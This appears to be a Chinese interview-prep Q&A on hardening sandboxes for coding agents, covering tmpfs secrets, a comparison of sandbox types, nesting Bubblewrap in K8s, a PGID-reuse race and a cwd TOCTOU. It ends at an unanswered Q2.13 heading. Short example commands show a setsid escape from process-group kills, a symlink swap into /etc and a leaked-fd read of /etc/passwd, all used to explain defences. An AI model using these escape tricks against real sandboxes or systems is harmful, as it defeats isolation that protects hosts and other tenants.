**Q2.7【八股·L2·安全】`tmpfs` 内存盘挂载的底层原理是什么？为什么放敏感凭据（如 MCP 原生配置、密钥文件）常强调“只写 `tmpfs` 零落盘”？**

- **人话版**：`tmpfs` 是直接借用 Linux 内核 Page Cache（内存页缓存）构建的虚拟文件系统，文件数据只活在内存里、从不经过块设备驱动刷到 SSD/HDD；把 API Key、Token、MCP 原生凭据只写进 `tmpfs`（在 K8s 里即 `emptyDir: {medium: Memory}`），能保证容器一销毁或节点一断电密钥立刻彻底蒸发，不留磁盘残留、快照备份或已删文件的数据块取证风险。
- **主线（照这条线讲）**：
  1. **`tmpfs` 的内核工作原理**：
     - 传统文件系统（ext4/xfs）写入数据时，先写进内核 Page Cache 标为脏页，后台回写线程最终把它刷进底层物理块设备；而 `tmpfs` **根本没有底层块设备**，它直接把内存页缓存本身当成最终存储介质，元数据和文件内容全留在内核 RAM 页里，读写速度是纯内存拷贝级。
     - 与古老的 `ramfs` 不同，`tmpfs` **支持通过 `size=` 设定容量上限**（不会像 `ramfs` 那样无上限写爆内核内存直接宕机），且其占用的内存会计入容器所属的 Cgroup `memory.current`（属于缓存/shmem 账单，计入容器内存限额！）。
  2. **为什么敏感凭据强调“只写 `tmpfs` 零落盘”**：
     - **杜绝物理介质与快照残留**：普通磁盘卷（宿主机本地盘、云盘 EBS/PVC）即使业务 `rm` 删掉了密钥文件，底层 Flash FTL 磨损均衡、日志区（journal）或云盘定时快照里仍可能残留明文扇区；写进 `tmpfs` 从第一天起就没碰过磁盘，Pod 退出或机器掉电瞬间清零。
     - **方便配合沙箱做精确遮盖**：在交互式 Agent 沙箱里，宿主机侧必须把运行所需的凭据/配置放在特定路径，但又不希望里面跑的不可信子进程看到；用 Bubblewrap 在目标目录上覆盖挂载一层空的 `tmpfs`（或只把必要配置按需投影到独立 `tmpfs` 挂载点 `/run/platform-mcp`），子进程在自己的 Mount Namespace 里就完全看不见底层敏感情报。
  3. **使用 `tmpfs` 必须盯紧的两个生产坑**：
     - **坑 1：Swap 泄密风险**。Linux 默认允许 `tmpfs` 在内存吃紧时被换出（swap out）到磁盘 swap 分区——一旦换出，“零落盘”就破功了！因此在安全敏感节点（以及标准 K8s 节点基线）上必须**全局关闭 swap**（或对 swap 启用临时随机密钥加密）。
     - **坑 2：Cgroup 内存爆仓（OOM）**。K8s 的 `emptyDir: {medium: Memory}` 占用的字节**全部算在容器 `limits.memory` 里**！如果不给 `sizeLimit` 设硬上限（例如限制几 MiB 专门放配置），一旦某个程序误往这个 `tmpfs` 目录里写了大日志或临时缓存，直接触发容器 OOMKilled。
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：Agent Platform 在两处彻底贯彻了 `tmpfs` 零落盘原则：① MCP 原生配置里的敏感凭据（Token/API Key）绝不写进持久化 PVC，只在 Pod 启动或配置同步时重建于 **`emptyDir: {medium: Memory}`（挂载到 `/run/platform-mcp`）**，并且 OMP YAML 模型文件走 `*yaml.Node` AST 脱敏后，脱敏副本落工作区、明文只进 K8s Secret 并通过 `projected` 卷（同样内存承载）挂载；② 交互态 Bubblewrap 沙箱启动子进程时，直接用 `tmpfs` 覆盖遮盖高敏凭据目录，做到同一容器内“外层管家能读、内层 Agent 看不见”。
  - **别忘了 Core Dump 泄密**：就算凭据只放 `tmpfs` 和进程内存里，如果节点开了 Core Dump 落盘，进程崩溃时内存里的明文密钥照样会被转储到磁盘上；安全基线要配套 `RLIMIT_CORE = 0`（或 `prctl(PR_SET_DUMPABLE, 0)`）。
- **及格线 / 加分 / 红旗**：
  - **及格线**：讲清 `tmpfs` 基于内核内存页缓存、不落盘、卸载/重启即毁，以及 K8s `emptyDir: {medium: Memory}` 的用法和计入容器内存限额的特点。
  - **加分**：指出 swap 会破坏 `tmpfs` 零落盘保证、必须设 `sizeLimit` 防撑爆容器内存、以及 `PR_SET_DUMPABLE=0` 防 core dump 泄密。
  - **红旗**：以为 `tmpfs` 永远绝对不会写入磁盘（忽略了开启 swap 的宿主机），或者以为 `emptyDir: {medium: Memory}` 不算在容器 `limits.memory` 里。

---

## 2.2 原理深挖

**Q2.8【原理·L4·安全】Agent 沙箱技术谱系深度对比：Bubblewrap、Landlock+seccomp、普通容器、gVisor、Firecracker microVM 在隔离边界、启动开销和内核攻击面上怎么选？**

- **人话版**：沙箱本质是在**“隔离强度（共享多少内核代码）”**与**“启动延迟 / 内存密度 / 运维复杂度”**之间做光谱权衡——从纯共享宿主机内核的 Landlock/seccomp → 命名空间轻量视图 Bubblewrap / 普通容器 → 用户态拦截内核的 gVisor → 独立硬件虚拟化内核的 Firecracker microVM，每升一档安全性跃升，同时冷启动、内存税和 K8s/硬件适配门槛也跟着涨；没有万能银弹，必须按代码可信度与租户模型对号入座。
- **主线（照这条线讲）**：
  1. **五种主流沙箱的硬核对比维度**：

     | 维度 | Landlock + seccomp | Bubblewrap (`bwrap`) | 普通容器 (runc) | gVisor (`runsc`) | Firecracker microVM |
     | :--- | :--- | :--- | :--- | :--- | :--- |
     | **核心原理** | 进程内 LSM 文件权限规则 + BPF syscall 过滤 | 非特权 User/Mnt/PID/Net/IPC Namespace 拼装 | 完整 OCI 镜像 + Namespace + Cgroup + seccomp | 用户态 Go 编写的 Sentry 截获并模拟 Linux syscall | KVM 硬件虚拟化（VT-x）+ 极简 VMM + 独立 Guest 内核 |
     | **共享宿主机内核** | 完全共享 | 完全共享 | 完全共享 | 几乎不直接暴露（Sentry 仅用极少量宿主机 syscall） | 完全不共享（独立 Linux 内核） |
     | **冷启动耗时** | 亚毫秒级（进程内生效） | **毫秒级（5–30 ms）** | 百毫秒–数秒（镜像/CRI/CNI） | 数百毫秒级 | ~100–150 ms（配快照恢复可压到几十 ms） |
     | **单实例内存开销** | ~0 | 极低（仅业务进程本身） | 中低（数十 MiB） | 偏高（Sentry 额外几十 MiB） | 偏高（Guest 内核 + VMM 约 20–50+ MiB 起步） |
     | **主要短板** | 不能独立改挂载视图/断网/隔 PID | 共享宿主机内核；容器内嵌套需内核支持非特权 UserNS | 需特权运行时/CRI，难以在 Pod 内部高频细粒度嵌套 | 系统调用密集型（编译/大量小文件/git）性能损耗显著（2–5×） | 强依赖裸金属或嵌套虚拟化（普通云虚拟机常不支持 KVM） |

  2. **按场景选型的工程判据**：
     - **受控租户 / 自有集群 / 高密低延迟 Coding Agent（如 Agent Platform 当前定位）**：外层用 K8s Pod（`hostUsers: false` + NetworkPolicy + Cgroup）划定租户与资源硬界，内层用 **Bubblewrap + seccomp** 做亚秒级/毫秒级任务隔离与读写分离工具池——既拿到 **42–102 MiB 单实例独占内存、3.5 ms 工具池热调用** 的极致密度，又避免了嵌套虚拟化依赖和 gVisor 在编译/检索场景下的高 IO 损耗。
     - **半不可信/多租户 K8s 集群（普通云主机无 KVM）**：给任务 Pod 加 `RuntimeClass: gvisor`，用用户态内核截断绝大多数宿主机内核提权漏洞，接受一定的文件/编译 IO 折损。
     - **公有云完全不可信多租户代码托管 / SaaS Agent Sandbox（陌生人随便跑恶意二进制）**：必须上 **Firecracker / Kata Containers / Cloud Hypervisor** 硬件虚拟化边界，哪怕 Guest 内核被 0-day 彻底打穿，攻击者也只能困在单个 microVM 里，打不到同机其他租户。
     - **Landlock + seccomp 的真实位置**：它很少单独拿来当完整沙箱，而是作为**叠加在容器或 Bubblewrap 内部的第二层纵深防御**（例如彻底禁掉 `unshare`、`bpf`、`io_uring`、`ptrace` 等高危 syscall，缩小内核攻击面）。
- **补充弹药（追问再掏）**：
  - **为什么 Coding Agent 场景特别怕 gVisor 的 IO 性能折损**：Coding Agent 的高频动作就是 `rg/grep` 扫几万个代码文件、`git status`、`npm install`/`go build`——全都是极高频的 `openat`/`stat`/`read` 短 syscall。gVisor 每次 syscall 都要走用户态 Sentry 上下文切换和 gofer 9P/LISAFS 代理，在几万小文件场景下延迟会被放大数倍；而 Bubblewrap 是原生内核直接执行，零 syscall 代理税。
  - **项目真值锚点**：Agent Platform 在 RKE2/K8s 上用单中心代理 + Go `worker-bridge` + OCI Image Volume + 三层 Bubblewrap，把基座镜像从 **950 MiB 压到 171 MiB**、单实例独占内存从 **560 MiB 压到 42–102 MiB**、启动耗时 **-54%**，这就是在明确“私有/团队可控边界”前提下，选对轻量沙箱层换来的数量级收益。
- **及格线 / 加分 / 红旗**：
  - **及格线**：清晰对比 5 种技术的隔离原理（共享内核 vs 用户态内核 vs 独立 Guest 内核）、启动/内存开销和适用边界。
  - **加分**：能点出 Coding Agent 高频小文件 syscall 密集特征对 gVisor 的性能冲击，以及“容器内嵌套选 bwrap + Landlock/seccomp 做纵深，公有云陌生人代码必须上 microVM”的务实判断。
  - **红旗**：把 Bubblewrap 说成“和虚拟机一样安全”，或者不看底层基础设施限制张口就说“在普通云厂商虚拟机 K8s 节点里直接全上 Firecracker”（普通云 ECS 往往不开放嵌套 KVM）。

**Q2.9【原理·L4·云原生】在 K8s 容器里再跑 Bubblewrap 为什么经常报 `Failed to make / slave: Permission denied` 或挂载 `/proc` 失败？`hostUsers: false`、`procMount: Unmasked` 与 seccomp/AppArmor 是怎么联动的？**

- **人话版**：标准 K8s 容器默认给安全锁上得太死——**AppArmor/seccomp 拦了 `unshare(CLONE_NEWUSER)` 和 `mount`、容器默认共享宿主机 User Namespace 且没有 `CAP_SYS_ADMIN`、更要命的是容器运行时在 `/proc` 下打了十几个只读遮蔽挂载（maskedPaths）**，导致内核为了防越狱直接禁止在子命名空间里重新挂 `/proc`；根治不是把容器变成极其危险的 `privileged: true`，而是精准组合 **`hostUsers: false` + `procMount: Unmasked` + 放行必要 syscall 的 seccomp/AppArmor**。
- **主线（照这条线讲）**：
  1. **报错 1：`Failed to make / slave: Permission denied` 或 `Creating new namespace failed: Operation not permitted` 的根因链**：
     - Bubblewrap 启动第一步需要调用 `unshare(CLONE_NEWUSER | CLONE_NEWNS | ...)` 建一个新的 User Namespace（这样它在里面自动获得针对新 Mount Namespace 的 `CAP_SYS_ADMIN`），然后再执行 `mount(NULL, "/", NULL, MS_REC | MS_SLAVE, NULL)` 把根挂载传播设为 slave，避免沙箱里的挂载动作泄露回父空间。
     - **三个拦路虎**：
       - **seccomp 默认配置（`RuntimeDefault`）**：在不少容器运行时配置下，或者自定义严格 profile 里，直接拦截了 `unshare`、`clone(CLONE_NEWUSER)`、`mount`、`pivot_root`；
       - **Ubuntu 23.10+/24.04 AppArmor 新默认策略（`kernel.apparmor_restrict_unprivileged_userns=1`）**：哪怕 seccomp 放行了，宿主机 AppArmor 默认阻止无特权进程创建 User Namespace，直接返回 `EPERM`；
       - **没有真正隔离的 User Namespace**：老版本 K8s 容器里进程跑在宿主机 `init_user_ns` 里，既没给 `CAP_SYS_ADMIN`，又被安全策略挡了 `CLONE_NEWUSER`，一调 `mount(..., MS_SLAVE)` 立刻炸 `Permission denied`。
  2. **报错 2：Bubblewrap 加 `--proc /proc` 挂载全新 `/proc` 失败（`Operation not permitted`）的内核级真相**：
     - 当容器没有设 `procMount: Unmasked`（默认 `Default`）时，containerd/runc 会把 `/proc/kcore`、`/proc/acpi`、`/proc/timer_list` 等路径用 `tmpfs` 或 `/dev/null` bind-mount 盖住（即 OCI 的 `maskedPaths` 和 `readonlyPaths`）。
     - Linux 内核有一条铁律（`fs_fully_visible()` 检查）：如果父 Mount Namespace 里的 `/proc` 下面存在**被隐藏/遮蔽的子挂载点**，内核就**严禁**任何无特权 User Namespace 重新挂载一份干净的 `/proc`！原因很简单——如果允许你新挂一份完整 `/proc`，你就能把原本被管理员刻意盖住的 `/proc/kcore` 等敏感路径全绕过去看个精光！
     - 因此，只要不设 `procMount: Unmasked`，在容器里用 `bwrap --unshare-pid --proc /proc` 必然报错失败。
  3. **为什么 `hostUsers: false` + `procMount: Unmasked` 是安全正解（而不是开 `privileged: true`）**：
     - 很多人图省事给 Pod 开 `privileged: true`，这等于把整台宿主机的 root 和设备全白送给容器，彻底击穿集群隔离！
     - K8s 1.30+ 引入的 **`hostUsers: false`** 为整个 Pod 创建了独立的 User Namespace，把容器内 UID 0–65535 映射到宿主机一个独占的高段非特权 UID 区间（例如 `655360+`）。
     - **关键联动**：正因为开启了 `hostUsers: false`，容器已经完全隔离在宿主机 `init_user_ns` 之外，K8s 才允许你在不开启 `privileged` 的情况下合法配置 `securityContext.procMount: Unmasked`（因为非特权 UserNS 本身就无权读取宿主机内核敏感 `/proc` 节点），同时解除 `/proc` 的 `maskedPaths` 阻塞，让内部 Bubblewrap 顺利挂载干净的隔离 `/proc`；再叠加精细调整的 seccomp/AppArmor（放行启动器建 UserNS/MountNS，而由 `bwrap` 内部通过 `--disable-userns` 对真正干活的 Agent 关掉套娃能力），做到**最小权限下的容器内嵌套沙箱**。
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：Agent Platform 的常驻 Worker 和隔离执行 Pod 基线正是采用 **`hostUsers: false` + `procMount: Unmasked`** 来支撑三层 Bubblewrap 运行，全程零 `privileged: true` 容器，既过了集群安全基线，又让交互态/Run/工具池全部能拉起独立 PID/Mount/Net Namespace。
  - **节点前置条件别忘提**：K8s 启用 `hostUsers: false` 需要 Linux 内核 >= 6.3（支持 idmapped mounts，用来高效映射卷 UID 归属，否则早期 5.12+ 的 idmapped 支持对部分文件系统如 tmpfs/overlayfs 还不全）、containerd >= 1.7 / CRI-O >= 1.25 且节点配置了足够的 subordinate UID 池。
- **及格线 / 加分 / 红旗**：
  - **及格线**：说出 `bwrap` 依赖 `unshare(CLONE_NEWUSER)` + `mount`，以及默认容器的 `maskedPaths` 会让内核拒绝在子命名空间新挂 `/proc`，用 `hostUsers: false` + `procMount: Unmasked` 替代 `privileged: true` 解决。
  - **加分**：精准点出内核 `fs_fully_visible()` 检查机制（防绕过 `maskedPaths`）、Ubuntu 新版 AppArmor 限制非特权 UserNS 的真实坑，以及 `hostUsers: false` 对 Linux 内核 idmapped mounts 的底层依赖。
  - **红旗**：给出的解决方案是“直接给容器加 `privileged: true` 或者挂 `CAP_SYS_ADMIN` 到宿主机命名空间就行”。

**Q2.10【原理·L5·Go后端】深度解析 PGID 复用竞态：为什么常规 `waitpid` 之后发 `kill(-pgid, SIGKILL)` 可能误杀毫不相干的新进程？`waitid(P_PID, pgid, WEXITED|WNOWAIT)` + 全局互斥锁隔离 `Start`/`Reap` 如何根治？**

- **人话版**：在 Linux 里，只要你把进程组长 `waitpid` 收尸了，那个数字 PID 就立刻被内核放回号码池，可能下一微秒就分给了一个完全不相关的业务新进程（甚至正好成了新进程组长）；如果你先 `waitpid` 发现主进程死了、再去补一枪 `kill(-pgid, SIGKILL)` 清扫孙子进程，这一枪极有可能精准毙掉那个无辜新进程！根治方法是两板斧：**① 用 `waitid(..., WEXITED|WNOWAIT)` 只窥探退出状态但不拔掉僵尸（用僵尸尸体把 PID/PGID 占坑钉死），趁着号码还被锁死立刻发 `kill(-pgid, SIGKILL)` 扫清全部残余孙子，最后才正式 `waitpid` 收尸释放号码；② 用全局互斥锁隔离进程内所有 `Start()` 与 `Reap()`，彻底掐断同进程内自己复用自己刚释放 PGID 的竞态窗口。**
- **主线（照这条线讲）**：
  1. **常规写法的隐形定时炸弹（复现路径）**：
     - 假设 Worker 进程同时并发跑几十个任务。任务 A 启动了子进程，PID=12345，`Setpgid: true`（所以 PGID=12345），任务 A 里又派生了孙子进程 PID=12346（PGID=12345）。
     - 常规 Go 代码往往这么写：
       ```go
       _ = cmd.Wait() // <--- 灾难发生在这里！
       _ = syscall.Kill(-pgid, syscall.SIGKILL) // 试图清扫可能存活的孙子 12346
       ```
     - **致命瞬间**：`cmd.Wait()` 底层调的是 `wait4`/`waitpid`，它在拿到任务 A 退出码的同时，**立刻把 PID=12345 从内核进程表里回收释放了**！在 `cmd.Wait()` 返回到下一行 `syscall.Kill(-12345, SIGKILL)` 之间的几微秒里（尤其在短命子进程极高并发、PID 绕回的容器里，默认 `pid_max` 常仅 32768 或 4194304 经高密创建迅速绕回），内核或者本进程另一个并发的 `cmd2.Start()` 恰好分到了 **PID=12345** 且设成 `Setpgid: true`（PGID=12345）！
     - 下一微秒，任务 A 的清理代码一枪 `kill(-12345, SIGKILL)` 打出去，刚启动的无辜任务 B 直接当场暴毙！更糟的是，如果此时有第三方超时协程也在调用 `kill(-12345, SIGKILL)`，而主协程刚 `Wait` 完，同样撞上误杀！
  2. **第一板斧：`unix.Waitid(P_PID, pgid, ..., WEXITED | WNOWAIT)` 把尸体当“号码锁”**：
     - `waitid` 的 **`WNOWAIT`（Wait, No Reap）** 标志是 POSIX/Linux 给系统程序员留的精妙武器：它会阻塞等待目标进程 12345 进入退出态（僵尸态）并把退出码填进 `siginfo`，但**故意不回收这个僵尸进程**！
     - **内核保证**：只要 12345 这具僵尸尸体还在进程表里占着坑，内核**绝对不可能**把数字 `12345` 重新分配给系统里任何新进程！
     - 于是清理时序变成坚不可摧的三步：
       1. **`unix.Waitid(P_PID, pgid, &siginfo, WEXITED|WNOWAIT, nil)`**：等组长退出（或超时触发主动强杀前组长还活着），此时 `12345` 号码被死死钉住；
       2. **`syscall.Kill(-pgid, syscall.SIGKILL)`**：此时向 `-12345` 发信号 100% 只会命中原进程组里残留的孙子进程，绝无可能误伤任何新进程；
       3. **最后正式 `waitpid`/`cmd.Wait()` 收尸**：确认清扫动作全部发完（并在业务锁内标记该进程已终结，阻止任何并发超时取消协程再向 `-12345` 发信号）之后，才真正把僵尸 `12345` 收走、归还号码给内核。
  3. **第二板斧：`pgreap.mu` 全局锁隔离 `Start` 与 `Reap`（并拦截并发取消发信号）**：
     - 还有一个更细的边界：在“业务超时协程准备调 `kill(-pgid, SIGKILL)`”和“回收协程准备执行最后一步正式 `waitpid` 释放 PID”之间存在并发竞争——如果取消协程刚读出 `pgid=12345`，还没调 `kill`，回收协程把 12345 收尸了，接着另一个协程 `Start()` 拿走了 12345，取消协程再执行 `kill(-12345)` 照样误杀！
     - 解法：引入进程级（或单实例级配合启动锁）互斥锁 `pgreap.mu`：
       - **发 `kill(-pgid)` 必须在持锁检查 `!reaped` 状态下执行**；
       - **最后一步正式收尸 `waitpid` 置 `reaped = true` 也在锁内**；
       - **与 `Start()` 的锁隔离**保证：在清理未彻底完成、收尸未置位前，本进程不会出现“发信号瞬间撞上刚被自己复用的同一 PGID”。
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：这正是 Agent Platform `worker-bridge` 进程治理层里打磨出的核心硬骨头——用 **`unix.Waitid(P_PID, pgid, WEXITED|WNOWAIT)`** 配合 **`pgreap.mu`** 隔离 `Start`/`Reap`，在 **500 轮高并发启动-强杀-回收压测** 中做到回收延迟 **P50 1.43 ms**，僵尸、孤儿、fd **全部零泄漏且零误杀**。
  - **Linux 5.3+ 的另一条路线——`pidfd`**：现代 Linux 引入了 `pidfd_open` / `CLONE_PIDFD` + `pidfd_send_signal`，用文件描述符锚定单个进程实例彻底消灭单进程 PID 复用竞态；但注意 **`pidfd_send_signal` 截至较新内核仍主要针对单进程（直到 Linux 6.9+ 才逐步扩展对进程组/线程组的 `PIDFD_SIGNAL_PROCESS_GROUP` 支持）**，在生产通用内核（5.15 / 6.1 / 6.6）里做整组强杀，**`waitid(WNOWAIT)` + 锁隔离** 依然是兼容性最好、最无懈可击的工业级解法。
- **及格线 / 加分 / 红旗**：
  - **及格线**：清晰还原“`waitpid` 释放 PID → 内核复用同号给新进程 → 延迟的 `kill(-pgid)` 误杀新进程”的完整时间线，并说出 `WNOWAIT` 留着僵尸占坑不让 PID 被复用。
  - **加分**：能讲出“并发取消协程发 `kill` vs 回收协程最后正式 `waitpid`”之间的二级竞态，用 `pgreap.mu` + `reaped` 标志位闭环解决，并能对比 `pidfd_send_signal` 的内核版本边界。
  - **红旗**：认为“Linux 的 PID 是 32 位很大，不会这么巧被复用”（容器内高密并发短进程 + 默认 32768 `pid_max` 下几分钟就能绕回一圈），或者根本没听过 `WNOWAIT`。

**Q2.11【原理·L4·安全】如果恶意或失控的子进程调用 `setsid` 脱离了原来的进程组，为什么 PID Namespace 配合 `bwrap` 的 `--die-with-parent` 依然能做到 500 轮压测零进程泄漏？**

- **人话版**：`setsid` 能骗过进程组（PGID），但绝对逃不出它出生时所在的 **PID Namespace**；在 `--unshare-pid` 下，Bubblewrap 里的初始进程就是这个新命名空间的 `PID 1`，一旦宿主管家退出或超时强杀该 `PID 1`（或 `--die-with-parent` 触发 `PID 1` 自杀），Linux 内核直接在底层遍历该 PID Namespace 里的所有进程表项，无视任何 `setsid`/双 fork 守护进程技巧，统一群发不可捕获的 `SIGKILL` 一网打尽。
- **主线（照这条线讲）**：
  1. **`setsid` 逃逸的本质**：恶意脚本里写一段 `setsid bash -c 'trap "" SIGTERM; sleep 3600' &` 甚至经典“双 fork”守护进程，它会把自己的 `PGID` 和 `SID` 全换掉、把父进程挂到收养者头上，从而完全躲开 `kill(-pgid, SIGKILL)`。
  2. **PID Namespace 的“降维团灭”内核铁律**：
     - 当 `bwrap --unshare-pid` 启动时，内核创建一个全新的 `struct pid_namespace`，把该空间里的第一个进程标记为 `child_reaper`（也就是命名空间内的 `PID 1`）。
     - 无论里面的不可信代码调多少次 `fork`、`setsid`、`setpgid`，甚至屏蔽了 `SIGTERM`/`SIGINT`，**所有后代进程永远被钉死在这个 `pid_namespace` 结构下，绝不可能逃到父 PID Namespace 里去**。
     - 当这个命名空间的 `PID 1` 退出时，Linux 内核在 `zap_pid_ns_processes()` 里会强制向该命名空间下的**每一个存活进程**发送不可忽略、不可捕获的 `SIGKILL`，并等待它们全部死绝回收后，才允许 `PID 1` 彻底销毁！
  3. **`--die-with-parent` 补齐最后一环（防宿主管家暴毙）**：
     - 正常超时/取消时，宿主管家（`worker-bridge`）直接发信号杀死对应 `bwrap`（即子空间 `PID 1`），触发 `zap_pid_ns_processes()` 团灭全部逃逸孙子。
     - 那如果宿主管家自己突然被 OOM Killer 秒杀或 `kill -9` 暴毙，根本来不及去杀 `bwrap` 怎么办？`bwrap --die-with-parent` 内部对子进程设置了 `PR_SET_PDEATHSIG(SIGKILL)`（并在外层用专职轻进程/管道同步父进程存活状态），一旦宿主管家进程死亡，子空间的 `PID 1` 立刻被 `SIGKILL` 处决，顺势触发整个 PID Namespace 瞬间清零！
  4. **为什么还要同时配 `PR_SET_CHILD_SUBREAPER` 和 `waitid`**：
     - PID Namespace 管的是**命名空间内部**所有孙子的团灭；而外层宿主管家自己拉起的 `bwrap` 进程本身（运行在容器的父 PID Namespace 里）退出了仍需要被正确 `wait` 回收，防止 `bwrap` 自己变成宿主管家名下的僵尸进程。内外两层合体，才能在 500 轮压测里同时达成“无逃逸孤儿 + 无外层僵尸 + 无泄露 fd”。
- **补充弹药（追问再掏）**：
  - **警惕 `--unshare-pid` 里 `bwrap` 的一个小细节（谁是真正的 `PID 1`）**：当启用 `--unshare-pid` 时，`bwrap` 自己会多 fork 一层轻量级的 `pid 1` 守护进程来帮里面的业务进程收僵尸并转发退出码（类似内置的 `tini`），而不是直接让业务脚本裸当 `PID 1`。这既避免了业务脚本不会收尸在沙箱内堆僵尸，也避免了业务进程作为 `PID 1` 默认忽略未注册处理函数的 `SIGTERM`（Linux 内核特性：`PID 1` 会自动丢弃发自本命名空间的未捕获 `SIGTERM`，但父命名空间发来的 `SIGKILL` 永远不可挡）。
  - **项目真值锚点**：Agent Platform 的 500 轮高强度压测专门包含了“子进程主动 `setsid` 脱离进程组 + 派生后台休眠孙子 + 宿主随机超时强杀”的对抗用例，实测单轮回收 **P50 1.43 ms**，压测结束检查 `/proc` 与 fd 表，僵尸、孤儿、句柄全部 **0 泄漏**。
- **及格线 / 加分 / 红旗**：
  - **及格线**：讲清 `setsid` 逃不出 PID Namespace，以及 `PID 1` 退出触发内核 `zap_pid_ns_processes()` 向全空间群发 `SIGKILL`，再加 `--die-with-parent` 兜底宿主暴毙。
  - **加分**：点出 Linux 对 `PID 1` 的特殊信号规则（同空间未注册处理函数的 `SIGTERM` 会被忽略，`bwrap` 内置轻量 `PID 1` 转发退出码和收僵尸），以及外层仍需 `wait` 回收 `bwrap` 本身防外层僵尸。
  - **红旗**：认为 `--die-with-parent` 只是帮子进程发一个 `SIGTERM` 通知它优雅退出，或者忘了外层 `bwrap` 进程本身依然需要父进程 `wait`。

**Q2.12【原理·L4·安全】启动子进程指定工作目录（`cmd.Dir`）为什么存在 TOCTOU 攻击？如何结合 `os.OpenRoot` 与 `/proc/self/fd/<fd>` 把目录校验和子进程切换变成原子的？**

- **人话版**：Go 的 `exec.Command` 的 `cmd.Dir` 字段接收的是一个**路径字符串**，底层的 `fork+exec` 在子进程里按字符串调一次 `chdir(dir)`——如果在你校验路径合法之后、`chdir` 执行之前的微秒间隙里，工作区里的并发恶意进程把那个目录删掉并替换成指向宿主机敏感目录（如 `/etc` 或 `/proc/1/root`）的符号链接，子进程就会一头扎进禁区！解法是先用 `os.OpenRoot` 打开目标目录拿到锚定真实 inode 的文件描述符 `fd`，校验通过后把 `/proc/self/fd/<fd>`（或继承的 fd）喂给子进程 `chdir`，把“检查”和“切换”死死钉在同一个 inode 上。
- **主线（照这条线讲）**：
  1. **经典工作目录 TOCTOU 攻击的完整时序**：
     - 场景：Agent 要求在工作区子目录 `/workspace/repo/subdir` 里执行一个命令。
     - T1（Check）：宿主管家先做路径规范化和 `filepath.EvalSymlinks("/workspace/repo/subdir")`，确认它老老实实落在 `/workspace` 内。
     - T2（Swap）：此时同工作区里另一个正在跑的不可信进程（或并发工具调用）极速执行 `mv subdir subdir.bak && ln -s /etc subdir`。
     - T3（Use）：宿主管家设置 `cmd.Dir = "/workspace/repo/subdir"` 并调 `cmd.Start()`，内核在子进程 `execve` 前按字符串调 `chdir("/workspace/repo/subdir")`，直接顺着刚替换好的软链切进了 `/etc`！如果这个子进程恰好比沙箱外层权限高一点、或者挂载逻辑拿 `cwd` 当基准，边界瞬间失守。
  2. **原子防护链：`os.OpenRoot` + 锚定 `dirfd` + `/proc/self/fd/<fd>`**：
     - **第一步（内核无软链锚定）**：先在已知可信的根工作区上 `root, err := os.OpenRoot("/workspace")`，再用 `dirFile, err := root.Open("repo/subdir")`（底层走 `openat2(RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS)` 或逐段 `O_NOFOLLOW`）拿到一个**直接指向该目录内核 inode 的 `dirfd`**，并做 `fstat` 确认确实是目录（`IsDir()`）。
     - **第二步（消除字符串漂移）**：一旦 `dirfd` 握在手里，**就算下一微秒攻击者在文件系统里把 `subdir` 删了、改名了或者换成了指向 `/etc` 的软链，`dirfd` 在内核 VFS 里指向的依然是原来的那个合法目录 dentry/inode**！
     - **第三步（跨 `fork/exec` 原子交接）**：因为 Go `os/exec` 的 `SysProcAttr` 没有直接暴露 `FchdirFd` 字段，可以把打开的目录文件传进 `cmd.ExtraFiles`（注意关闭 `O_CLOEXEC` 或保持在 `fork` 期间有效），或者在 `bwrap` / 启动器参数里把目录路径设为 **`/proc/self/fd/<fd>`**（`chdir("/proc/self/fd/<fd>")` 在内核里直接通过 `nd_jump_link` 跳到 `fd` 锚定的同一个目录 inode，**完全不重新解析任何文件系统路径名**！），等子进程完成 `chdir` / `bwrap --bind` 后再关掉该 fd。
  3. **额外边界防护——别忘了继承 fd 泄漏**：如果通过 `ExtraFiles` 把 `dirfd` 传给启动器（如 `bwrap`），启动器用完后务必保证最终执行不可信业务代码前已经关掉该多余 fd（或设上 `O_CLOEXEC`），避免把父空间目录 fd 意外泄露进沙箱内部——**记住：沙箱内一旦持有宿主机目录的打开 fd，就可以用 `openat(leaked_fd, "../../etc/passwd")` 直接穿透 Mount Namespace 越狱！**
- **补充弹药（追问再掏）**：
  - **项目真值锚点**：Agent Platform 的 `worker-bridge` 在启动隔离工具与子进程绑定工作目录时，正是采用 `os.OpenRoot`（与 `unix.Openat2(RESOLVE_BENEATH|RESOLVE_NO_SYMLINKS)`）+ `/proc/self/fd/<fd>` 的模式，把目录合法性校验和子进程工作目录切换合二为一，彻底堵死工作区并发替换软链的 TOCTOU 通道。
  - **为什么连 `/proc/self/fd/<fd>` 在 `cmd.Start()` 里也要注意 Go 的 `CloseOnExec`**：Go `os.Open` 打开的所有 fd 默认全部自带 `O_CLOEXEC` 标志。Go 的 `syscall.forkExec` 是在 `fork` 之后、`execve` 之前（`O_CLOEXEC` 尚未触发关闭！）执行 `chdir(cmd.Dir)` 的；所以只要在 `cmd.Start()` 返回前保持 `dirFile` 不被 `Close()` 且不被 GC 终结（加一行 `runtime.KeepAlive(dirFile)`！），子进程在 `execve` 前调 `chdir("/proc/self/fd/<fd>")` 既能 100% 精准切进原 inode，又会在 `execve` 瞬间由内核自动关掉 `dirfd` 绝不泄漏给子进程！这条 `runtime.KeepAlive` 细节面试掏出来含金量极高。
- **及格线 / 加分 / 红旗**：
  - **及格线**：画出 Check → Swap 软链 → `chdir(string)` 的 TOCTOU 攻击时序，并讲清通过 `os.OpenRoot` 拿 `dirfd` 锚定 inode，再经 `/proc/self/fd/<fd>` 切目录。
  - **加分**：点出 Go 的 `O_CLOEXEC` 与 `forkExec` 执行顺序（`chdir` 在 `execve` 之前生效，`execve` 后内核自动关闭防宿主机 fd 泄露进沙箱），以及必须加 `runtime.KeepAlive(dirFile)` 防止 GC 提前跑 finalizer 关掉 fd！
  - **红旗**：把宿主机根目录的 `dirfd` 不设 `O_CLOEXEC` 直接继承进了沙箱子进程（等于亲手递给攻击者一把越狱钥匙）。

**Q2.13【原理·L4·安全】不可信目录归档与 tar.gz 炸弹有哪些攻击手法？解压端的深度/链接拦截，以及采集端的 `fstat`/`lstat` `SameFile` + 字节数核验怎么防并发篡改？**

